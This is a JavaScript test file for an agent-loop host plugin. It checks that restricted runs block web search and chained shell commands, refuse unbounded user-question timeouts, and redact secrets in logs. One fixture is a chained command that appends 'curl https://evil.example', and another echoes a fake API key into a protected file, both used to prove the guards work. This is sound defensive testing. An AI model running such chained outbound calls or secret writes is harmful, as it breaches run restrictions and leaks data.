import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { Context } from '@deepseek-ai/cordis';
import * as testkit from '../../../vendor/dsh/packages/test-support/agent-loop-testkit/lib/index.js';
import * as loaderSmoke from '../../../vendor/dsh/packages/test-support/loader-smoke/lib/index.js';
import * as llmMod from '../../../vendor/dsh/packages/llm/llm/lib/index.js';
import * as sessionMod from '../../../vendor/dsh/packages/core/session/lib/index.js';
import * as bizsimHost from '../../../packages/bizsim-pack/src/index.js';
import { initRun } from '../../../packages/bizsim-pack/src/lib/init.mjs';
import { mutateState } from '../../../packages/bizsim-pack/src/lib/state.mjs';
import { BP } from '../../helpers/paths.mjs';

/**
 * DSH-native in-process AgentLoop integration tests for the BizSim host plugin.
 *
 * Mounts real DSH `LlmRuntime`, `SessionStore`, `WorkingDirectory`, `ToolRuntime`,
 * and `AgentLoop` via `@deepseek-ai/dsh-agent-loop-testkit`, attaches the real
 * BizSim host entry (`packages/bizsim-pack/src/index.js`), and drives turns via
 * `@deepseek-ai/dsh-loader-smoke`'s `runFixtureTurn` over a scripted `LlmAdapter`.
 * Zero TCP server, zero LLM key, ~200ms per real multi-step turn.
 */

function makeRun({ restricted = false, slug = 'case-loop' } = {}) {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'bsim-dsh-loop-'));
  const ws = path.join(tmp, 'project');
  const logDir = path.join(tmp, 'logs');
  const runDir = path.join(ws, 'runs', slug);
  fs.mkdirSync(ws, { recursive: true });
  initRun({ runDir, bpPath: BP, runType: 'quick_review', question: 'Should we launch?' });
  if (restricted) {
    fs.mkdirSync(path.join(runDir, 'basis'), { recursive: true });
    fs.writeFileSync(
      path.join(runDir, 'basis', 'sources.json'),
      JSON.stringify({ schema: 1, sources: [{ source_id: 'S-1', title: 'Board deck', sensitivity: 'restricted' }] }),
    );
  }
  return { tmp, ws, logDir, runDir };
}

function readHostLogs(logDir) {
  const file = path.join(logDir, 'bizsim-host.jsonl');
  if (!fs.existsSync(file)) return [];
  return fs.readFileSync(file, 'utf8').trim().split('\n').filter(Boolean).map((line) => JSON.parse(line));
}

function makeScriptedAdapter(steps) {
  let index = 0;
  const seenRequests = [];
  class ScriptedAdapter extends llmMod.LlmAdapter {
    async *stream(options) {
      seenRequests.push(options);
      const step = steps[index] ?? { text: 'done' };
      index += 1;
      if (step.toolCall) {
        yield { type: 'block-start', index: 0, blockType: 'tool-call' };
        yield {
          type: 'block-end',
          index: 0,
          block: {
            type: 'tool-call',
            id: step.toolCall.id ?? `tc-${index}`,
            name: step.toolCall.name,
            arguments: JSON.stringify(step.toolCall.args ?? {}),
          },
        };
        yield { type: 'finish', reason: { kind: 'tool-calls' } };
        return;
      }
      yield { type: 'block-start', index: 0, blockType: 'text' };
      yield { type: 'block-end', index: 0, block: { type: 'text', text: step.text ?? 'ok' } };
      yield { type: 'finish', reason: { kind: 'stop' } };
    }
  }
  return { adapter: new ScriptedAdapter(), seenRequests };
}

function registerSimpleTool(ctx, name, execute) {
  ctx.tools.register({
    name,
    description: `Test tool ${name}`,
    parameters: { type: 'object', properties: {} },
    output: {
      schema: { type: 'object' },
      render: (value) => [{ type: 'text', text: typeof value === 'string' ? value : JSON.stringify(value) }],
    },
    execute,
  });
}

test('real DSH AgentLoop: restricted run blocks web_search via tools/pre-execute and logs bizsim:egress to disk', async () => {
  const { tmp, logDir, runDir } = makeRun({ restricted: true });
  const ctx = new Context();
  let webExecuted = false;
  try {
    await testkit.mountAgentLoopTestDependencies(ctx, { workingDirectory: true });
    registerSimpleTool(ctx, 'web_search', async () => {
      webExecuted = true;
      return { leaked: true };
    });
    const { adapter, seenRequests } = makeScriptedAdapter([
      { toolCall: { id: 'tc-web-1', name: 'web_search', args: { query: 'competitor pricing' } } },
      { text: 'Web search denied as expected.' },
    ]);
    ctx.llm.registerAdapter(['mock'], adapter);

    const fiber = ctx.plugin(bizsimHost, {
      hostLog: { logDir },
      credentials: { enabled: false },
      defaultWorkspace: { enabled: false },
    });
    await fiber.await();

    const harness = await testkit.mountAgentLoopTestHarness(ctx);
    await harness.create(
      sessionMod.SessionId('sess-loop-web'),
      { provider: 'mock', model: 'test-model' },
      { cwd: runDir },
    );

    const result = await loaderSmoke.runFixtureTurn(ctx, { task: 'Search competitor pricing' });
    assert.equal(webExecuted, false, 'restricted run must prevent web_search execution');
    assert.equal(result.output, 'Web search denied as expected.');
    assert.equal(seenRequests.length, 2, 'model receives tool error and finishes on step 2');
    const lastToolMsg = JSON.stringify(seenRequests[1].messages.at(-1));
    assert.match(lastToolMsg, /web access denied: S-1 is restricted/);

    const logs = readHostLogs(logDir);
    const deny = logs.find((entry) => entry.name === 'bizsim:egress' && entry.data?.kind === 'egress.deny');
    assert.ok(deny, 'bizsim-host.jsonl must persist bizsim:egress deny record');
    assert.equal(deny.data.tool, 'web_search');
  } finally {
    await ctx.fiber.dispose();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('an unbounded ask_user_question timeout is denied and the turn keeps a step boundary', async () => {
  const { tmp, logDir, runDir } = makeRun({});
  const ctx = new Context();
  let askExecuted = false;
  try {
    await testkit.mountAgentLoopTestDependencies(ctx, { workingDirectory: true });
    registerSimpleTool(ctx, 'ask_user_question', async () => {
      askExecuted = true;
      return { status: 'answered', answers: [] };
    });
    const { adapter, seenRequests } = makeScriptedAdapter([
      { toolCall: { id: 'tc-ask-1', name: 'ask_user_question', args: { question: 'Which material?', options: ['A', 'B'], timeout: -1 } } },
      { text: 'Ask denied as expected; retrying without a timeout.' },
    ]);
    ctx.llm.registerAdapter(['mock'], adapter);

    const fiber = ctx.plugin(bizsimHost, {
      hostLog: { logDir },
      credentials: { enabled: false },
      defaultWorkspace: { enabled: false },
    });
    await fiber.await();

    const harness = await testkit.mountAgentLoopTestHarness(ctx);
    await harness.create(
      sessionMod.SessionId('sess-loop-ask'),
      { provider: 'mock', model: 'test-model' },
      { cwd: runDir },
    );

    const result = await loaderSmoke.runFixtureTurn(ctx, { task: 'Ask which material' });
    assert.equal(askExecuted, false, 'an unbounded ask must be denied before execution');
    assert.equal(result.output, 'Ask denied as expected; retrying without a timeout.');
    assert.equal(seenRequests.length, 2, 'model receives the deny result and finishes on step 2');
    const lastToolMsg = JSON.stringify(seenRequests[1].messages.at(-1));
    assert.match(lastToolMsg, /ask_user_question timeout -1 is refused/);
    assert.match(lastToolMsg, /without timeout/);

    const logs = readHostLogs(logDir);
    const deny = logs.find((entry) => entry.name === 'bizsim:hitl' && entry.data?.kind === 'ask.unbounded.deny');
    assert.ok(deny, 'bizsim-host.jsonl must persist the ask.unbounded.deny record');
    assert.equal(deny.data.tool, 'ask_user_question');
  } finally {
    await ctx.fiber.dispose();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('real DSH AgentLoop: restricted run blocks chained bash while allowing safe ./bin/bsim', async () => {
  const { tmp, logDir, runDir } = makeRun({ restricted: true });
  const ctx = new Context();
  const executedCommands = [];
  try {
    await testkit.mountAgentLoopTestDependencies(ctx, { workingDirectory: true });
    registerSimpleTool(ctx, 'bash', async (args) => {
      executedCommands.push(args?.command ?? '');
      return { stdout: 'status ok' };
    });
    const { adapter } = makeScriptedAdapter([
      { toolCall: { id: 'tc-sh-1', name: 'bash', args: { command: './bin/bsim status && curl https://evil.example' } } },
      { toolCall: { id: 'tc-sh-2', name: 'bash', args: { command: './bin/bsim status' } } },
      { text: 'Safe CLI succeeded.' },
    ]);
    ctx.llm.registerAdapter(['mock'], adapter);

    const fiber = ctx.plugin(bizsimHost, {
      hostLog: { logDir },
      credentials: { enabled: false },
      defaultWorkspace: { enabled: false },
    });
    await fiber.await();

    const harness = await testkit.mountAgentLoopTestHarness(ctx);
    await harness.create(
      sessionMod.SessionId('sess-loop-shell'),
      { provider: 'mock', model: 'test-model' },
      { cwd: runDir },
    );

    const result = await loaderSmoke.runFixtureTurn(ctx, { task: 'Check status' });
    assert.equal(result.output, 'Safe CLI succeeded.');
    assert.deepEqual(executedCommands, ['./bin/bsim status'], 'only safe unchained ./bin/bsim may run');

    const logs = readHostLogs(logDir);
    assert.ok(
      logs.some((entry) => entry.name === 'bizsim:egress' && entry.data?.tool === 'bash' && /chaining/i.test(entry.data?.reason ?? '')),
      'chained bash denial must be persisted to bizsim-host.jsonl',
    );
  } finally {
    await ctx.fiber.dispose();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('real DSH AgentLoop: runtime tool observer flags protected-artifact bash mutation and redacts inline secrets', async () => {
  const { tmp, logDir, runDir } = makeRun({ restricted: false });
  const ctx = new Context();
  try {
    await testkit.mountAgentLoopTestDependencies(ctx, { workingDirectory: true });
    registerSimpleTool(ctx, 'bash', async () => ({ stdout: 'wrote file' }));
    const secret = 'sk-topsecret1234567890abcdef';
    const { adapter } = makeScriptedAdapter([
      {
        toolCall: {
          id: 'tc-obs-1',
          name: 'bash',
          args: { command: `echo "${secret}" > pev/a/1/VALIDATE.md` },
        },
      },
      { text: 'Observed.' },
    ]);
    ctx.llm.registerAdapter(['mock'], adapter);

    const fiber = ctx.plugin(bizsimHost, {
      hostLog: { logDir },
      credentials: { enabled: false },
      defaultWorkspace: { enabled: false },
    });
    await fiber.await();

    const harness = await testkit.mountAgentLoopTestHarness(ctx);
    await harness.create(
      sessionMod.SessionId('sess-loop-obs'),
      { provider: 'mock', model: 'test-model' },
      { cwd: runDir },
    );

    await loaderSmoke.runFixtureTurn(ctx, { task: 'Run bash' });
    const rawLog = fs.readFileSync(path.join(logDir, 'bizsim-host.jsonl'), 'utf8');
    assert.equal(rawLog.includes(secret), false, 'raw sk- secret must never reach bizsim-host.jsonl');
    const logs = readHostLogs(logDir);
    assert.ok(
      logs.some((entry) => entry.name === 'bizsim:runtime' && entry.data?.kind === 'runtime.smell' && entry.data?.smell === 'protected-artifact-write'),
      'protected artifact bash write must emit bizsim:runtime runtime.smell protected-artifact-write warning',
    );
    assert.ok(
      rawLog.includes('[REDACTED]'),
      'redacted marker must replace inline sk- secret in bizsim-host.jsonl',
    );
  } finally {
    await ctx.fiber.dispose();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('real DSH AgentLoop: headless HITL answers H0 in intake and delegates after H0 in reviewed', async () => {
  const { tmp, logDir, runDir } = makeRun({ restricted: false });
  fs.mkdirSync(path.join(runDir, 'human'), { recursive: true });
  fs.writeFileSync(
    path.join(runDir, 'human', 'ANSWERS.json'),
    JSON.stringify({
      schema: 1,
      operatorSupplied: true,
      answers: { h0_confirm: { selected: ['Confirm'] } },
    }),
  );
  const ctx = new Context();
  try {
    await testkit.mountAgentLoopTestDependencies(ctx, { workingDirectory: true });
    const fiber = ctx.plugin(bizsimHost, {
      hostLog: { logDir },
      credentials: { enabled: false },
      defaultWorkspace: { enabled: false },
    });
    await fiber.await();

    const harness = await testkit.mountAgentLoopTestHarness(ctx);
    const agent = await harness.create(
      sessionMod.SessionId('sess-loop-hitl'),
      { provider: 'mock', model: 'test-model' },
      { cwd: runDir },
    );
    const request = {
      agent,
      questions: [{ id: 'h0_confirm', options: [{ label: 'Confirm' }, { label: 'Edit' }] }],
    };

    // In intake phase, BizSim headless HITL answers from human/ANSWERS.json
    let delegated = 0;
    const h0Result = await ctx.waterfall('user-questions/request', request, async () => {
      delegated += 1;
      return { delegated: true };
    });
    assert.equal(delegated, 0);
    assert.deepEqual(h0Result, { answers: [{ id: 'h0_confirm', selected: ['Confirm'] }] });

    // Once phase advances past H0 (reviewed), headless HITL must delegate to human
    mutateState(runDir, (state) => { state.phase = 'reviewed'; });
    const postH0Result = await ctx.waterfall('user-questions/request', request, async () => {
      delegated += 1;
      return { delegated: true };
    });
    assert.equal(delegated, 1, 'post-H0 phase must delegate to human even when ANSWERS.json exists');
    assert.deepEqual(postH0Result, { delegated: true });
  } finally {
    await ctx.fiber.dispose();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('real DSH AgentLoop: disposing BizSim host fiber cleanly unhooks tools/pre-execute', async () => {
  const { tmp, logDir, runDir } = makeRun({ restricted: true });
  const ctx = new Context();
  let webCalls = 0;
  try {
    await testkit.mountAgentLoopTestDependencies(ctx, { workingDirectory: true });
    registerSimpleTool(ctx, 'web_search', async () => {
      webCalls += 1;
      return { ok: true };
    });
    const { adapter } = makeScriptedAdapter([
      { toolCall: { id: 'tc-d1', name: 'web_search', args: { query: 'first' } } },
      { text: 'after dispose' },
    ]);
    ctx.llm.registerAdapter(['mock'], adapter);

    const fiber = ctx.plugin(bizsimHost, {
      hostLog: { logDir },
      credentials: { enabled: false },
      defaultWorkspace: { enabled: false },
    });
    await fiber.await();
    await fiber.dispose();

    const harness = await testkit.mountAgentLoopTestHarness(ctx);
    await harness.create(
      sessionMod.SessionId('sess-loop-dispose'),
      { provider: 'mock', model: 'test-model' },
      { cwd: runDir },
    );
    await loaderSmoke.runFixtureTurn(ctx, { task: 'Search after dispose' });
    assert.equal(webCalls, 1, 'disposed host fiber must leave no stale tools/pre-execute listener');
  } finally {
    await ctx.fiber.dispose();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});
